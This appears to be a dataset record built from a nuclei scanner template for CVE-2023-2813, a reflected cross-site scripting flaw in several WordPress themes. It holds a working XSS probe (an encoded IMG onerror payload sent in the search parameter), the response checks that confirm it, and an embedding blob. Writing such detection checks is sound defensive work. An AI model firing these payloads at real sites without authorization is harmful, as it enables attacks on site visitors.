# Slot: 8eda3e10af8ff8f7
## Domain
security/nuclei/medium

## Invariant
Wordpress Multiple Themes - Reflected Cross-Site Scripting

## Context
tags: wpscan, cve, cve2023, wordpress, wp-theme, xss, ajaydsouza, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2023/CVE-2023-2813.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?s={{str}}%3CIMG%20%22%22%22%3E%3CIMG%20SRC=/%20onerror=%22alert(document.domain)%22%3E%3C/img%3E/{{random}}/']

## Gate
- word part=body values=['<IMG SRC=/ onerror="alert(document.domain)"></img>', 'wp-content/theme'] cond=and
- status part=body values=[200] cond=or

## Embedding
8ej7+gf78P779Q0GEBD8BgUR9fwYCwnl3wH55vjMAfP2+BUN8RL6GgIG7wP+4wcF+P0c7gcW/wUNDeYR/gK8HAkX8vPtDewIDB0NCwHw+u/6B/r1EgP8EhoDBdQh8NjqG/z6f/jwCvQXAO3qAP0G9hLd/u/p/RsAB+wX/wUSDxcIEP0BAgsB+gT+G//4EwPs/CjoFAMA7x/yB+YaDf0LDBYI+S/90AIS+ur78gjq+v3yFw0LCv7pGQXwAf0RDfja4gEUFvf1E+4gA/4J5goJ+PT89gwO/f7/6DQbEef7+Ib08w7z6xD08hEZBf3i/gMS3//3//kJ3hQBLB0F8g79FNkUEAX3AAUFBQLsDPX79w/9BvfyDxH44Pzz9Aj2COwHBQ3wL//vHgL0BgTwBPQNEf0ACQoO/vEg/+/q6vwQ/JoDCRH39wzc5/r7C/cJBRoV/gUB6v9GF/4A/BIHCeoAGfgBCwUDFgDwCeby+e4SCP4HDwvw7RAHAfP/9wUJBQ7u

## Metadata
- source: marked
- severity: medium
